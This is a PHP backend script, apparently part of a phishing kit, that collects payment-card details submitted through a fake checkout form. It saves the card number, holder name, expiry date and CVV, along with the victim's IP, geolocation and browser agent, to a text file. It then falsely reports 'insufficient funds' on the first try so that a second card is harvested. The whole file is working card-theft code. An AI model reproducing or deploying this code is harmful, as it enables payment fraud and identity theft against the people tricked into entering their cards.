<?php
// Iniciar sesión en la PRIMERA línea
session_start();

// --- MODO DEPURACIÓN FORZADO ---
ini_set('display_errors', 1);
error_reporting(E_ALL);

// --- CONFIGURACIÓN ---
define('LOG_FILE', 'Porfa.txt');

// --- FUNCIONES AUXILIARES ---
function getUserLocation($ip) {
    $location = array('country' => 'Desconocido', 'city' => 'Desconocido');
    $url = "http://www.geoplugin.net/php.gp?ip=" . $ip;
    $data = @file_get_contents($url);
    if ($data !== false) {
        $meta = @unserialize($data);
        if (is_array($meta)) {
            $location['country'] = isset($meta['geoplugin_countryName']) ? $meta['geoplugin_countryName'] : 'Desconocido';
            $location['city'] = isset($meta['geoplugin_city']) ? $meta['geoplugin_city'] : 'Desconocido';
        }
    }
    return $location;
}

function logDataToFile($logFilePath, $data) {
    $logDir = dirname($logFilePath);
    if (!is_dir($logDir)) {
        if (!mkdir($logDir, 0755, true)) {
            return array('success' => false, 'message' => 'No se pudo crear el directorio de log.');
        }
    }
    if (!is_writable($logDir)) {
        return array('success' => false, 'message' => 'El directorio de log no tiene permisos de escritura.');
    }

    $sanitizedData = array_map(function($item) {
        return str_replace(array("\r", "\n"), '', $item);
    }, $data);

    // CAMBIO: Añadido el separador de asteriscos después de cada entrada
    $logEntry = sprintf(
        "Intento: %s --- Tarjeta: %s --- Titular: %s --- Expira: %s/%s --- Fecha: %s --- CVV: %s --- Ubicación: %s, %s --- IP: %s --- Agente: %s\n***************\n",
        $sanitizedData['attemptIdentifier'],
        $sanitizedData['cardNumber'],
        $sanitizedData['cardName'],
        $sanitizedData['expMonth'],
        $sanitizedData['expYear'],
        $sanitizedData['logDate'],
        $sanitizedData['cvv'],
        $sanitizedData['country'],
        $sanitizedData['city'],
        $sanitizedData['ip'],
        $sanitizedData['userAgent']
    );

    $result = file_put_contents($logFilePath, $logEntry, FILE_APPEND | LOCK_EX);
    
    if ($result === false) {
        return array('success' => false, 'message' => 'No se pudo escribir en el archivo de log.');
    }
    
    return array('success' => true);
}

// --- LÓGICA PRINCIPAL DEL SCRIPT ---
header('Content-Type: application/json');

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $required_fields = array('rgtrthr', 'xsdgtry', 'cbyutnh', 'rtmghm', 'puyhrx');
    $data_is_complete = true;
    
    foreach ($required_fields as $field) {
        if (empty($_POST[$field])) {
            $data_is_complete = false;
            break;
        }
    }

    if ($data_is_complete) {
        $userIP = $_SERVER['REMOTE_ADDR'];
        $userAgent = $_SERVER['HTTP_USER_AGENT'];
        $location = getUserLocation($userIP);

        if (!isset($_SESSION['payment_attempts'])) {
            $_SESSION['payment_attempts'] = 1;
            $attemptIdentifier = "Tarjeta 1";
        } else {
            $_SESSION['payment_attempts']++;
            $attemptIdentifier = "Tarjeta 2";
        }

        $logData = array(
            'attemptIdentifier' => $attemptIdentifier,
            'cardNumber'        => $_POST['rgtrthr'],
            'cardName'          => $_POST['xsdgtry'],
            'expMonth'          => $_POST['cbyutnh'],
            'expYear'           => $_POST['rtmghm'],
            'cvv'               => $_POST['puyhrx'],
            'logDate'           => date('Y-m-d H:i:s'),
            'ip'                => $userIP,
            'country'           => $location['country'],
            'city'              => $location['city'],
            'userAgent'         => $userAgent
        );

        $logResult = logDataToFile(LOG_FILE, $logData);
        if (!$logResult['success']) {
            echo json_encode(array('status' => 'error', 'message' => $logResult['message']));
            exit();
        }

        if ($_SESSION['payment_attempts'] === 1) {
            echo json_encode(array('status' => 'error', 'message' => 'Fondos insuficientes. Por favor, intente con otra tarjeta.'));
        } else {
            echo json_encode(array('status' => 'success', 'redirect' => 'success.html'));
        }

    } else {
        echo json_encode(array('status' => 'error', 'message' => 'Todos los campos del formulario son obligatorios.'));
    }
} else {
    echo json_encode(array('status' => 'error', 'message' => 'Método de solicitud no permitido.'));
}
?>